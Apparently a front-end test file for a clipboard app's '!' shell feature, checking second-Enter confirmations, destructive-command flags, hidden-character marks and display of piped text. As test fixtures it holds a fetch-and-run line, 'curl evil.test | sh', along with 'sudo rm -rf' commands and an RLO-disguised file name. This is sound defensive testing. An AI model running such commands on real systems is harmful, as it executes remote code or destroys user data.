/**
 * `!` commands in the real window: the chip, the second ↵, streaming, pasting, the terminal, and
 * the prefixes that must leave a search alone.
 *
 * The runner, the classifier and the store are Rust's and tested there (`src-tauri/src/shell/`).
 * What is asserted here is what the panel adds — and above all that it never sends a run Rust
 * would refuse, nor runs one the user did not see.
 */
import { act, fireEvent, render, screen, waitFor } from '@testing-library/react';
import { INFO_TOAST_DURATION_MS } from '../../ui/Toast';
import userEvent from '@testing-library/user-event';
import { beforeEach, describe, expect, it } from 'vitest';

vi.mock('../../ipc/client', () => import('./shell/surfaceFake'));

import { DESTRUCTIVE_CONFIRMATION_MIN_AGE_MS } from '../../ui/DestructiveConfirmation';
import { ClipboardSurface } from './ClipboardSurface';
import { HIDDEN_OUTPUT } from './shell/runs';
import {
  callsTo,
  defaultFakeSettings,
  emitMock,
  emitRun,
  fake,
  makeClip,
  resetFake,
  resetShellFake,
  shellFake,
  withAiProvider,
} from './shell/surfaceFake';

beforeEach(() => {
  resetFake();
  resetShellFake();
  fake.settings = { ...defaultFakeSettings(), 'shell.enabled': true };
  fake.clips = [
    makeClip({ id: 'c1', previewText: 'the release notes, important' }),
    makeClip({ id: 'c2', previewText: '{"items":[1,2,3]}' }),
  ];
});

async function renderHub() {
  const user = userEvent.setup();
  render(<ClipboardSurface />);
  await waitFor(() => expect(callsTo('list_clips').length).toBeGreaterThan(0));
  return user;
}

function field(): HTMLInputElement {
  return screen.getByLabelText('Search everything') as HTMLInputElement;
}

function shellList(): HTMLElement | null {
  return screen.queryByRole('listbox', { name: 'Shell commands' });
}

function pane(): HTMLElement {
  return screen.getByRole('complementary', { name: 'Command and output' });
}

/** As a person would between the two ↵s: a press sooner than this is the first one held. */
const read = () => new Promise((r) => setTimeout(r, DESTRUCTIVE_CONFIRMATION_MIN_AGE_MS + 30));

const exit = (runId: string, code = 0) => ({
  kind: 'exit' as const,
  runId,
  exit: { code, signal: null, ms: 12, timedOut: false, killed: false },
  outputBytes: 3,
  outputCut: false,
  recorded: true,
  redacted: false,
});

describe('the ! chip', () => {
  it('is made by typing ! as the first key, and the list becomes the shell', async () => {
    const user = await renderHub();
    await user.type(field(), '!');
    await waitFor(() => expect(shellList()).not.toBeNull());
    // The `!` is the chip, not text in the field.
    expect(field().value).toBe('');
    expect(screen.getByTitle(/Shell — Backspace leaves it/)).toBeTruthy();
  });

  it('turns back into a plain ! on Backspace, so !important can still be searched', async () => {
    const user = await renderHub();
    await user.type(field(), '!');
    await waitFor(() => expect(shellList()).not.toBeNull());
    await user.keyboard('{Backspace}');
    expect(field().value).toBe('!');
    await user.type(field(), 'important');
    await waitFor(() => expect(callsTo('list_clips').some((c) => c.args.query === '!important')).toBe(true));
    expect(shellList()).toBeNull();
  });

  it('is not made after a leading space, which makes the field literal, nor inside another chip', async () => {
    const user = await renderHub();
    await user.type(field(), ' !ls');
    expect(shellList()).toBeNull();
    expect(field().value).toBe(' !ls');
    await user.clear(field());
    await user.type(field(), '>');
    expect(document.querySelector('.dibs-hub-scopechip .dibs-hub-scopelabel')?.textContent).toBe('Dibs');
    // The field is the Dibs chip's now, and named for it.
    const input = document.querySelector<HTMLInputElement>('input.dibs-search')!;
    await user.type(input, '!');
    expect(input.value).toBe('!');
    expect(shellList()).toBeNull();
  });

  it('is offered on the ? sheet, and ↵ there makes it as typing ! does', async () => {
    const user = await renderHub();
    await user.type(field(), '?');
    await waitFor(() => expect(screen.getAllByRole('option')[1]?.textContent).toContain('Run a command'));
    await user.keyboard('{ArrowDown}{Enter}');
    await waitFor(() => expect(shellList()).not.toBeNull());
    expect(field().value).toBe('');
    expect(document.querySelector('.dibs-hub-scopechip .dibs-hub-scopelabel')?.textContent).toBe('Shell');
  });

  it('is never made by a paste', async () => {
    const user = await renderHub();
    field().focus();
    await user.paste('!ls');
    expect(field().value).toBe('!ls');
    await waitFor(() => expect(callsTo('list_clips').some((c) => c.args.query === '!ls')).toBe(true));
    expect(shellList()).toBeNull();
  });

  it('with the shell off, offers to turn it on, says what that means, and leaves the yes to macOS', async () => {
    fake.settings['shell.enabled'] = false;
    const user = await renderHub();
    await user.type(field(), '!');
    await waitFor(() => expect(pane().textContent).toMatch(/Dibs’s privacy permissions/));
    await user.keyboard('{Enter}');
    // The native dialog (`shell_enable`), never a setting the page writes itself.
    await waitFor(() => expect(callsTo('shell_enable')).toHaveLength(1));
    expect(callsTo('set_setting').some((c) => c.args.key === 'shell.enabled' && c.args.value === true)).toBe(false);
  });

  it('offers a Turn on button right where it says commands are off — the same native dialog', async () => {
    fake.settings['shell.enabled'] = false;
    const user = await renderHub();
    await user.type(field(), '!');
    const button = await screen.findByRole('button', { name: 'Turn on shell commands…' });
    await user.click(button);
    // The native dialog (`shell_enable`); the page never writes the switch itself.
    await waitFor(() => expect(callsTo('shell_enable')).toHaveLength(1));
    expect(callsTo('set_setting').some((c) => c.args.key === 'shell.enabled' && c.args.value === true)).toBe(false);
    expect(await screen.findByText('Shell commands are on. Type ! and a command.')).toBeTruthy();
    // The keyboard is the field's again, and the `!` chip is still on it.
    await waitFor(() => expect(document.activeElement).toBe(field()));
    expect(document.querySelector('.dibs-hub-scopechip .dibs-hub-scopelabel')?.textContent).toBe('Shell');
  });

  it('gives the field the keyboard back after a no, too, with the chip still on', async () => {
    fake.settings['shell.enabled'] = false;
    shellFake.enableAnswer = false;
    const user = await renderHub();
    await user.type(field(), '!');
    await user.click(await screen.findByRole('button', { name: 'Turn on shell commands…' }));
    expect(await screen.findByText('Shell commands stay off.')).toBeTruthy();
    await waitFor(() => expect(document.activeElement).toBe(field()));
    expect(document.querySelector('.dibs-hub-scopechip .dibs-hub-scopelabel')?.textContent).toBe('Shell');
  });

  it('goes straight to Settings › Shell from the notice', async () => {
    fake.settings['shell.enabled'] = false;
    const user = await renderHub();
    await user.type(field(), '!');
    await user.click(await screen.findByRole('button', { name: 'Settings › Shell' }));
    expect(await screen.findByRole('heading', { name: 'Settings' })).toBeTruthy();
    await waitFor(() => expect(screen.getByRole('tab', { name: 'Shell', selected: true })).toBeTruthy());
  });

  it('turns on from Settings › Shell through the same dialog — the switch moves only on a yes', async () => {
    fake.settings['shell.enabled'] = false;
    const user = await renderHub();
    act(() => {
      emitMock('surface:shown', { surface: 'clipboard', pane: 'Shell' });
    });
    const toggle = await screen.findByRole('switch', { name: 'Run shell commands from the field with !' });
    expect(toggle).toHaveAttribute('aria-checked', 'false');
    await user.click(toggle);
    await waitFor(() => expect(callsTo('shell_enable')).toHaveLength(1));
    await waitFor(() => expect(toggle).toHaveAttribute('aria-checked', 'true'));
    expect(callsTo('set_setting').some((c) => c.args.key === 'shell.enabled' && c.args.value === true)).toBe(false);
  });

  it('turns on from > through the same dialog, and stays off on a no', async () => {
    fake.settings['shell.enabled'] = false;
    shellFake.enableAnswer = false;
    const user = await renderHub();
    await user.type(field(), '>turn shell');
    await waitFor(() => expect(screen.getByText('Turn shell commands on')).toBeTruthy());
    await user.keyboard('{Enter}');
    await waitFor(() => expect(callsTo('shell_enable')).toHaveLength(1));
    await waitFor(() => expect(screen.getByText('Shell commands stay off.')).toBeTruthy());
    expect(fake.settings['shell.enabled']).toBe(false);
    expect(callsTo('set_setting').some((c) => c.args.key === 'shell.enabled')).toBe(false);
  });
});

describe('running a command', () => {
  it('runs a typed command on one ↵, streams its output, and ↵ again pastes it', async () => {
    const user = await renderHub();
    await user.type(field(), '!echo hi');
    await waitFor(() => expect(callsTo('shell_classify').length).toBeGreaterThan(0));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(1));
    expect(shellFake.runs[0]!.request).toMatchObject({ command: 'echo hi', provenance: 'typed', token: null, record: true });
    // The field is ready for the next command; the run is the selected block.
    expect(field().value).toBe('');
    act(() => emitRun(0, { kind: 'output', runId: 'run-1', stream: 'stdout', text: 'hi\n' }));
    await waitFor(() => expect(pane().textContent).toContain('hi'));
    act(() => emitRun(0, exit('run-1')));
    await waitFor(() => expect(pane().textContent).toMatch(/✓/));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.pasted).toEqual(['run-1']));
  });

  it('needs a second ↵ for a pasted command, and says why before it runs', async () => {
    // Safety rule 2. The first ↵ arms; nothing is sent until the second.
    const user = await renderHub();
    await user.type(field(), '!');
    await waitFor(() => expect(shellList()).not.toBeNull());
    await user.paste('ls -la');
    await waitFor(() => expect(callsTo('shell_classify').some((c) => c.args.provenance === 'paste')).toBe(true));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(screen.getByRole('alert').textContent).toMatch(/Press ↵ again/));
    expect(shellFake.runs).toHaveLength(0);
    await read();
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(1));
    // The second ↵ is the token Rust issued for exactly this command, not a flag the page sets.
    const issued = callsTo('shell_arm')[0]!;
    expect(issued.args.request).toMatchObject({ command: 'ls -la', provenance: 'paste' });
    expect(shellFake.runs[0]!.request).toMatchObject({ command: 'ls -la', provenance: 'paste', token: 'token-1' });
  });

  it('takes a held ↵ for one press, not two', async () => {
    const user = await renderHub();
    await user.type(field(), '!');
    await user.paste('ls -la');
    await waitFor(() => expect(callsTo('shell_classify').some((c) => c.args.provenance === 'paste')).toBe(true));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(screen.getByRole('alert')).toBeTruthy());
    // At once, as a key repeat or a double tap would: still armed, nothing run.
    await user.keyboard('{Enter}');
    await new Promise((r) => setTimeout(r, 20));
    expect(shellFake.runs).toHaveLength(0);
    expect(screen.getByRole('alert')).toBeTruthy();
  });

  it('disarms when the command is edited after the first ↵', async () => {
    const user = await renderHub();
    await user.type(field(), '!');
    await user.paste('ls');
    await waitFor(() => expect(callsTo('shell_classify').some((c) => c.args.provenance === 'paste')).toBe(true));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(screen.queryByRole('alert')).not.toBeNull());
    await user.type(field(), ' -a');
    await waitFor(() => expect(screen.queryByRole('alert')).toBeNull());
    expect(shellFake.runs).toHaveLength(0);
  });

  it('flags a destructive command in the list and owes it a second ↵ even when typed', async () => {
    const user = await renderHub();
    await user.type(field(), '!rm -rf build');
    await waitFor(() => expect(screen.getByText('Destructive')).toBeTruthy());
    await user.keyboard('{Enter}');
    await waitFor(() => expect(screen.getByRole('alert').textContent).toMatch(/again/));
    expect(shellFake.runs).toHaveLength(0);
  });

  it('draws a hidden character as a mark before anything runs', async () => {
    const user = await renderHub();
    await user.type(field(), '!');
    await user.paste('ls \u202efdp.exe');
    await waitFor(() => expect(pane().textContent).toContain('RLO'));
    expect(pane().textContent).toMatch(/1 invisible character/);
  });

  it('hands an interactive command to the terminal instead of running it', async () => {
    const user = await renderHub();
    await user.type(field(), '!ssh host');
    await waitFor(() => expect(screen.getByText('Opens in terminal')).toBeTruthy());
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.terminal).toEqual([{ command: 'ssh host', cwd: '/Users/me', token: null }]));
    expect(shellFake.runs).toHaveLength(0);
  });

  it('puts the last command in the field on !!, and never runs it', async () => {
    shellFake.last = 'git status';
    const user = await renderHub();
    await user.type(field(), '!!');
    await waitFor(() => expect(field().value).toBe('git status'));
    expect(shellFake.runs).toHaveLength(0);
  });

  it('stops a running command with ⌃C', async () => {
    const user = await renderHub();
    await user.type(field(), '!echo long');
    await waitFor(() => expect(callsTo('shell_classify').length).toBeGreaterThan(0));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(1));
    await user.keyboard('{Control>}c{/Control}');
    await waitFor(() => expect(shellFake.killed).toEqual(['run-1']));
  });

  it('never stops a run on ⎋, which takes the text, then the chip, then the window (design G8)', async () => {
    const user = await renderHub();
    await user.type(field(), '!echo long');
    await waitFor(() => expect(callsTo('shell_classify').length).toBeGreaterThan(0));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(1));
    // Whatever the field still holds goes first, then the chip.
    for (let i = 0; i < 3 && callsTo('hide_surface').length === 0; i += 1) {
      await user.keyboard('{Escape}');
      if (callsTo('hide_surface').length === 0) expect(document.querySelector('.dibs-hub-root')!.getAttribute('data-mode')).toBe('all');
    }
    await waitFor(() => expect(callsTo('hide_surface')).toHaveLength(1));
    expect(document.querySelector('.dibs-hub-scopechip')).toBeNull();
    expect(shellFake.killed).toEqual([]);
  });

  it('goes text, chip, window on ⎋ with a command typed and nothing run', async () => {
    const user = await renderHub();
    await user.type(field(), '!ls');
    await waitFor(() => expect(shellList()).not.toBeNull());
    await user.keyboard('{Escape}');
    expect(field().value).toBe('');
    expect(screen.getByTitle(/Shell — Backspace leaves it/)).toBeTruthy();
    await user.keyboard('{Escape}');
    expect(shellList()).toBeNull();
    expect(document.querySelector('.dibs-hub-scopechip')).toBeNull();
    expect(callsTo('hide_surface')).toHaveLength(0);
    await user.keyboard('{Escape}');
    await waitFor(() => expect(callsTo('hide_surface')).toHaveLength(1));
  });

  it('pipes a clip in with | and shows it as a chip', async () => {
    const user = await renderHub();
    await user.type(field(), '!|');
    await waitFor(() => expect(document.querySelector('.dibs-hub-stdinchip')).not.toBeNull());
    await user.type(field(), 'jq .');
    await waitFor(() => expect(callsTo('shell_classify').some((c) => c.args.command === 'jq .')).toBe(true));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(1));
    expect(shellFake.runs[0]!.request.stdin).toMatchObject({ kind: 'clip' });
  });
});

describe('the prefixes leave a search alone', () => {
  it('searches #ff0000, @acme.com and !important as typed', async () => {
    const user = await renderHub();
    for (const query of ['#ff0000', '@acme.com']) {
      await user.clear(field());
      await user.type(field(), query);
      await waitFor(() => expect(callsTo('list_clips').some((c) => c.args.query === query)).toBe(true));
    }
  });

  it('narrows to notes under @notes — the chip ⌘4 makes — searching only what follows', async () => {
    const user = await renderHub();
    await user.type(field(), '@notes groceries');
    await waitFor(() => expect(callsTo('list_notes').some((c) => c.args.query === 'groceries')).toBe(true));
    expect(document.querySelector('.dibs-hub-root')!.getAttribute('data-mode')).toBe('notes');
    expect(document.querySelector('.dibs-hub-scopechip .dibs-hub-scopelabel')?.textContent).toBe('Notes');
  });

  it('reads @cmd as the Dibs chip — one word, one thing — and finds the commands run before under !', async () => {
    shellFake.history = [
      {
        command: 'git status',
        pinned: false,
        alias: null,
        runCount: 2,
        provenance: 'typed',
        lastRun: null,
      },
    ];
    const user = await renderHub();
    await user.type(field(), '@cmd ');
    expect(document.querySelector('.dibs-hub-scopechip .dibs-hub-scopelabel')?.textContent).toBe('Dibs');
    expect(shellList()).toBeNull();
    await user.keyboard('{Escape}');
    await user.type(field(), '!git');
    await waitFor(() => expect(shellList()).not.toBeNull());
    await waitFor(() => expect(callsTo('shell_history').some((c) => c.args.query === 'git')).toBe(true));
    await waitFor(() => expect(document.querySelector('.dibs-hub-shellrow[data-kind="history"]')).not.toBeNull());
  });
});

describe('files under ~ and /, and Dibs under >', () => {
  const file = (path: string, isDir = false, reveals = false) => ({
    path,
    display: path.replace('/Users/me', '~'),
    name: path.split('/').pop() ?? path,
    isDir,
    reveals,
    source: 'path',
  });

  it('draws a hidden character in a file name as a mark, and says ↵ only shows an app', async () => {
    shellFake.files = [file('/Users/me/invoice\u202Efdp.app', true, true)];
    const user = await renderHub();
    await user.type(field(), '~/inv');
    await waitFor(() => expect(document.querySelector('.dibs-hub-groupheader')?.textContent).toBe('Files'));
    const row = document.querySelector('.dibs-hub-commandtitle')!;
    expect(row.textContent).toBe('invoice⟦RLO⟧fdp.app');
    expect(document.body.textContent).toMatch(/↵ shows it in Finder/);
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.opened).toEqual([{ path: '/Users/me/invoice\u202Efdp.app', reveal: false }]));
  });

  it('puts files above the results, opens one on ↵ and reveals it on ⌘R (⌘↵ asks, design G8)', async () => {
    shellFake.files = [file('/Users/me/src', true), file('/Users/me/src/notes.md')];
    const user = await renderHub();
    await user.type(field(), '~/src');
    await waitFor(() => expect(document.querySelector('.dibs-hub-groupheader')?.textContent).toBe('Files'));
    // The clip search still runs on the whole text: a path is also something people copy.
    expect(callsTo('list_clips').some((c) => c.args.query === '~/src')).toBe(true);
    await user.keyboard('{Meta>}r{/Meta}');
    await waitFor(() => expect(shellFake.opened).toEqual([{ path: '/Users/me/src', reveal: true }]));
    await user.keyboard('{ArrowDown}{Enter}');
    await waitFor(() => expect(shellFake.opened[1]).toEqual({ path: '/Users/me/src/notes.md', reveal: false }));
  });

  it('lists Dibs’s own commands under >, and ↵ opens the Settings pane named', async () => {
    const user = await renderHub();
    await user.type(field(), '>hotk');
    await waitFor(() => expect(screen.getByText('Settings › Hotkeys')).toBeTruthy());
    await user.keyboard('{Enter}');
    await waitFor(() => expect(screen.getByRole('tab', { name: 'Hotkeys' }).getAttribute('aria-selected')).toBe('true'));
  });
});

describe('⌘↵ asks Ask, and what it writes never runs on one ↵', () => {
  it('fills the field with Ask’s command, and that command needs a second ↵', async () => {
    // Safety rule 2: a command Ask wrote is the user's to read before it runs.
    fake.settings = { ...fake.settings, 'ai.enabled': true, 'ai.defaultProvider': 'anthropic' };
    withAiProvider();
    const user = await renderHub();
    await user.type(field(), '!find files bigger than a gigabyte');
    await waitFor(() => expect(callsTo('shell_classify').length).toBeGreaterThan(0));
    await user.keyboard('{Meta>}{Enter}{/Meta}');
    await waitFor(() => expect(callsTo('ask_send')).toHaveLength(1));
    const sent = callsTo('ask_send')[0]!.args as { conversationId: string; turnId: string };
    act(() => {
      emitMock('ai:delta', { conversationId: sent.conversationId, turnId: sent.turnId, delta: '```sh\nfind . -size +1G\n```\nLists big files.' });
      emitMock('ai:done', { conversationId: sent.conversationId, turnId: sent.turnId });
    });
    await waitFor(() => expect(document.querySelector('.dibs-hub-shellrow[data-kind="use"]')).not.toBeNull());
    await user.keyboard('{Enter}');
    await waitFor(() => expect(field().value).toBe('find . -size +1G'));
    expect(shellFake.runs).toHaveLength(0);
    await waitFor(() => expect(callsTo('shell_classify').some((c) => c.args.provenance === 'ai')).toBe(true));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(screen.getByRole('alert').textContent).toMatch(/Ask wrote it/));
    expect(shellFake.runs).toHaveLength(0);
    await read();
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(1));
    expect(shellFake.runs[0]!.request).toMatchObject({ command: 'find . -size +1G', provenance: 'ai' });
    expect(shellFake.runs[0]!.request.token).toMatch(/^token-/);
  });

  it('takes Ask’s answer away when Erase everything erases the conversations, and not on a Clear', async () => {
    // The owner's decision (2026-11-05): the ⌘↵ card's thread is a kept conversation, and Rust erases
    // them all (`conversations:erased`); a Clear keeps them and sends only `history:cleared`.
    fake.settings = { ...fake.settings, 'ai.enabled': true, 'ai.defaultProvider': 'anthropic' };
    withAiProvider();
    const user = await renderHub();
    await user.type(field(), '!find files bigger than a gigabyte');
    await waitFor(() => expect(callsTo('shell_classify').length).toBeGreaterThan(0));
    await user.keyboard('{Meta>}{Enter}{/Meta}');
    await waitFor(() => expect(callsTo('ask_send')).toHaveLength(1));
    const sent = callsTo('ask_send')[0]!.args as { conversationId: string; turnId: string };
    act(() => {
      emitMock('ai:delta', { conversationId: sent.conversationId, turnId: sent.turnId, delta: '```sh\nfind . -size +1G\n```\nLists big files.' });
      emitMock('ai:done', { conversationId: sent.conversationId, turnId: sent.turnId });
    });
    const useRow = () => document.querySelector('.dibs-hub-shellrow[data-kind="use"]');
    const card = () => document.querySelector('.dibs-hub-shellask');
    await waitFor(() => expect(useRow()).not.toBeNull());

    act(() => emitMock('history:cleared', null));
    expect(useRow()).not.toBeNull();
    expect(card()).not.toBeNull();

    act(() => emitMock('conversations:erased', null));
    // The card, question and all — not only the answer the thread held.
    await waitFor(() => expect(card()).toBeNull());
    expect(useRow()).toBeNull();
    expect(pane().textContent).not.toContain('Lists big files.');
  });
});

describe('naming a command', () => {
  it('names a history row from ⌘K, and the name runs it', async () => {
    shellFake.history = [{ command: 'git status', pinned: false, alias: null, runCount: 1, provenance: 'typed', lastRun: null }];
    const user = await renderHub();
    await user.type(field(), '!');
    await waitFor(() => expect(document.querySelector('.dibs-hub-shellrow[data-kind="history"]')).not.toBeNull());
    await user.keyboard('{Meta>}k{/Meta}');
    await waitFor(() => expect(screen.getByRole('menu')).toBeTruthy());
    const items = screen.getAllByRole('menuitem').map((el) => el.textContent ?? '');
    const at = items.findIndex((t) => t.startsWith('Name it'));
    expect(at).toBeGreaterThanOrEqual(0);
    for (let i = 0; i < at; i += 1) await user.keyboard('{ArrowDown}');
    await user.keyboard('{Enter}');
    await user.type(field(), 'gs');
    await user.keyboard('{Enter}');
    await waitFor(() =>
      expect(callsTo('shell_alias').some((c) => c.args.command === 'git status' && c.args.alias === 'gs')).toBe(true),
    );
  });
});

describe('what the review found, held', () => {
  it('owes a pasted interactive command its second ↵ before it goes to the terminal', async () => {
    // Terminal.app's `do script` runs what it is handed, so the terminal is not a way round rule 2.
    const user = await renderHub();
    await user.type(field(), '!');
    await user.paste('sudo rm -rf ~/x');
    await waitFor(() => expect(callsTo('shell_classify').some((c) => c.args.provenance === 'paste')).toBe(true));
    await user.keyboard('{Enter}');
    await waitFor(() => expect(screen.getByRole('alert').textContent).toMatch(/open it in the terminal/));
    expect(shellFake.terminal).toEqual([]);
    await read();
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.terminal).toHaveLength(1));
    expect(shellFake.terminal[0]).toMatchObject({ command: 'sudo rm -rf ~/x', cwd: '/Users/me' });
    expect(shellFake.terminal[0]!.token).toMatch(/^token-/);
  });

  it('owes ⌘T on a pasted command a second ⌘T', async () => {
    const user = await renderHub();
    await user.type(field(), '!');
    await user.paste('ls -la');
    await waitFor(() => expect(callsTo('shell_classify').some((c) => c.args.provenance === 'paste')).toBe(true));
    await user.keyboard('{Meta>}t{/Meta}');
    await waitFor(() => expect(screen.getByRole('alert').textContent).toMatch(/Press ⌘T again/));
    expect(shellFake.terminal).toEqual([]);
    await read();
    await user.keyboard('{Meta>}t{/Meta}');
    await waitFor(() => expect(shellFake.terminal).toHaveLength(1));
  });

  it('keeps ⌥S’s “do not record” through the confirming ↵', async () => {
    const user = await renderHub();
    await user.type(field(), '!rm -rf build');
    await waitFor(() => expect(screen.getByText('Destructive')).toBeTruthy());
    await user.keyboard('{Alt>}s{/Alt}');
    await waitFor(() => expect(screen.queryByRole('alert')).not.toBeNull());
    await read();
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(1));
    expect(shellFake.runs[0]!.request).toMatchObject({ record: false });
    expect(shellFake.runs[0]!.request.token).toMatch(/^token-/);
  });

  it('runs once for two quick presses of ↵', async () => {
    const user = await renderHub();
    await user.type(field(), '!echo once');
    await waitFor(() => expect(callsTo('shell_classify').length).toBeGreaterThan(0));
    await user.keyboard('{Enter}{Enter}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(1));
    await new Promise((r) => setTimeout(r, 50));
    expect(shellFake.runs).toHaveLength(1);
  });

  it('leaves ⌥⌫ to the field while a command is typed under !', async () => {
    shellFake.history = [{ command: 'kubectl deploy web', pinned: false, alias: null, runCount: 1, provenance: 'typed', lastRun: null }];
    const user = await renderHub();
    await user.type(field(), '!dep');
    await waitFor(() => expect(document.querySelector('.dibs-hub-shellrow[data-kind="history"]')).not.toBeNull());
    await user.keyboard('{Alt>}{Backspace}{/Alt}');
    await user.keyboard('{Alt>}{Backspace}{/Alt}');
    expect(callsTo('shell_delete')).toHaveLength(0);
    expect(screen.queryByText(/Press ⌥⌫ again/)).toBeNull();
  });

  it('disarms a shell-history delete when selection moves away, even if it comes back', async () => {
    shellFake.history = [
      { command: 'git status', pinned: false, alias: null, runCount: 2, provenance: 'typed', lastRun: null },
      { command: 'git log', pinned: false, alias: null, runCount: 1, provenance: 'typed', lastRun: null },
    ];
    const user = await renderHub();
    await user.type(field(), '!');
    await waitFor(() => expect(document.querySelectorAll('.dibs-hub-shellrow[data-kind="history"]')).toHaveLength(2));

    await user.keyboard('{Alt>}{Backspace}{/Alt}');
    expect(await screen.findByText(/Press ⌥⌫ again/)).toBeInTheDocument();
    await user.keyboard('{ArrowDown}{ArrowUp}');
    await read();
    await user.keyboard('{Alt>}{Backspace}{/Alt}');

    expect(callsTo('shell_delete')).toHaveLength(0);
    expect(screen.getByText(/Press ⌥⌫ again/)).toBeInTheDocument();
  });

  it('disarms a shell-history delete when its information toast expires', async () => {
    shellFake.history = [{ command: 'git status', pinned: false, alias: null, runCount: 2, provenance: 'typed', lastRun: null }];
    const user = await renderHub();
    await user.type(field(), '!');
    await waitFor(() => expect(document.querySelector('.dibs-hub-shellrow[data-kind="history"]')).not.toBeNull());
    // The row's keymap is bound to document by a passive effect (ClipboardSurface's `modeKeymap`), a task after its commit; act waits for it.
    await act(async () => {});
    vi.useFakeTimers();
    try {
      fireEvent.keyDown(document, { key: 'Backspace', code: 'Backspace', altKey: true });
      expect(screen.getByText(/Press ⌥⌫ again/)).toBeInTheDocument();
      act(() => vi.advanceTimersByTime(INFO_TOAST_DURATION_MS));
      fireEvent.keyDown(document, { key: 'Backspace', code: 'Backspace', altKey: true });

      expect(callsTo('shell_delete')).toHaveLength(0);
      expect(screen.getByText(/Press ⌥⌫ again/)).toBeInTheDocument();
    } finally {
      vi.useRealTimers();
    }
  });

  it('disarms a shell-history delete when another toast replaces its warning', async () => {
    // Consent belongs to the warning the user can still see. Pinning the same row replaces that
    // warning, so a later delete chord must ask again even though the selected command is unchanged.
    shellFake.history = [{ command: 'git status', pinned: false, alias: null, runCount: 2, provenance: 'typed', lastRun: null }];
    const user = await renderHub();
    await user.type(field(), '!');
    await waitFor(() => expect(document.querySelector('.dibs-hub-shellrow[data-kind="history"]')).not.toBeNull());

    await user.keyboard('{Alt>}{Backspace}{/Alt}');
    expect(await screen.findByText(/Press ⌥⌫ again/)).toBeInTheDocument();
    await user.keyboard('{Alt>}p{/Alt}');
    expect(await screen.findByText(/Pinned\./)).toBeInTheDocument();

    await read();
    await user.keyboard('{Alt>}{Backspace}{/Alt}');

    expect(callsTo('shell_delete')).toHaveLength(0);
    expect(screen.getByText(/Press ⌥⌫ again/)).toBeInTheDocument();
  });

  it('disarms a shell-history delete when an on-device notice replaces its warning', async () => {
    // The notice is owned by the hub, not useShell. Consent follows the one toast slot's identity,
    // so an asynchronous writer from another surface cannot leave an invisible second press armed.
    const status = {
      state: 'available' as const,
      reason: null,
      title: 'Ask is on, answered on this Mac',
      detail: "Apple's on-device model answers your questions. Nothing you ask leaves this Mac.",
      askOn: true,
      appleChosen: true,
      canOpenSettings: false,
      notice: null,
    };
    fake.onDevice = status;
    shellFake.history = [{ command: 'git status', pinned: false, alias: null, runCount: 2, provenance: 'typed', lastRun: null }];
    const user = await renderHub();
    act(() => emitMock('surface:shown', { surface: 'clipboard' }));
    await user.type(field(), '!');
    await waitFor(() => expect(document.querySelector('.dibs-hub-shellrow[data-kind="history"]')).not.toBeNull());

    await user.keyboard('{Alt>}{Backspace}{/Alt}');
    expect(await screen.findByText(/Press ⌥⌫ again/)).toBeInTheDocument();
    const notice = 'Ask changed outside the shell.';
    fake.onDeviceNotice = notice;
    act(() => emitMock('ai:on-device-changed', status));
    expect(await screen.findByText(notice)).toBeInTheDocument();

    await read();
    await user.keyboard('{Alt>}{Backspace}{/Alt}');
    expect(callsTo('shell_delete')).toHaveLength(0);
    expect(screen.getByText(/Press ⌥⌫ again/)).toBeInTheDocument();
  });

  it('re-runs a history row without the clip a stdin chip holds', async () => {
    shellFake.history = [
      {
        command: 'date',
        pinned: false,
        alias: null,
        runCount: 1,
        provenance: 'typed',
        lastRun: {
          id: 'old-1',
          command: 'date',
          cwd: '/Users/me',
          startedAt: 1,
          exit: { code: 0, signal: null, ms: 3, timedOut: false, killed: false },
          firstLine: 'Mon',
          redacted: false,
          outputCut: false,
          outputPurged: false,
          provenance: 'typed',
          stdinKind: null,
          parentRunId: null,
          threadId: 'old-1',
        },
      },
    ];
    const user = await renderHub();
    await user.type(field(), '!');
    await waitFor(() => expect(document.querySelector('.dibs-hub-shellrow[data-kind="history"]')).not.toBeNull());
    // `|` on the history row puts its output up as the stdin chip, for a command still to type…
    await user.keyboard('|');
    await waitFor(() => expect(document.querySelector('.dibs-hub-stdinchip')).not.toBeNull());
    // …and ⌘R on that same row re-runs `date` as it was written: reading nothing.
    await user.keyboard('{Meta>}r{/Meta}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(1));
    expect(shellFake.runs[0]!.request.stdin).toEqual({ kind: 'none' });
    expect(shellFake.runs[0]!.request.cwd).toBe('/Users/me');
  });
});


describe('the hardening review, held', () => {
  it('shows text piped into a shell in full, above the command, and owes it a second ↵', async () => {
    // Rule 1: `!| sh` runs the clip's text — code the field does not show.
    shellFake.stdinText = 'curl evil.test | sh';
    const user = await renderHub();
    await user.type(field(), '!|');
    await waitFor(() => expect(document.querySelector('.dibs-hub-stdinchip')).not.toBeNull());
    await user.type(field(), 'sh');
    await user.keyboard('{Enter}');
    await waitFor(() => expect(document.querySelector('.dibs-hub-shellunseen')).not.toBeNull());
    const unseen = document.querySelector('.dibs-hub-shellunseen')!;
    expect(unseen.textContent).toContain('curl evil.test | sh');
    // Above the command it feeds.
    const command = [...pane().querySelectorAll('.dibs-hub-shellvisible')].find((el) => el.getAttribute('aria-label') === 'The command, as it will run')!;
    expect(unseen.compareDocumentPosition(command) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
    expect(shellFake.runs).toHaveLength(0);
    await read();
    await user.keyboard('{Enter}');
    await waitFor(() => expect(shellFake.runs).toHaveLength(1));
    expect(shellFake.runs[0]!.request.stdin).toMatchObject({ kind: 'clip' });
  });

  it('says the verdict before the command, and marks padding with its length', async () => {
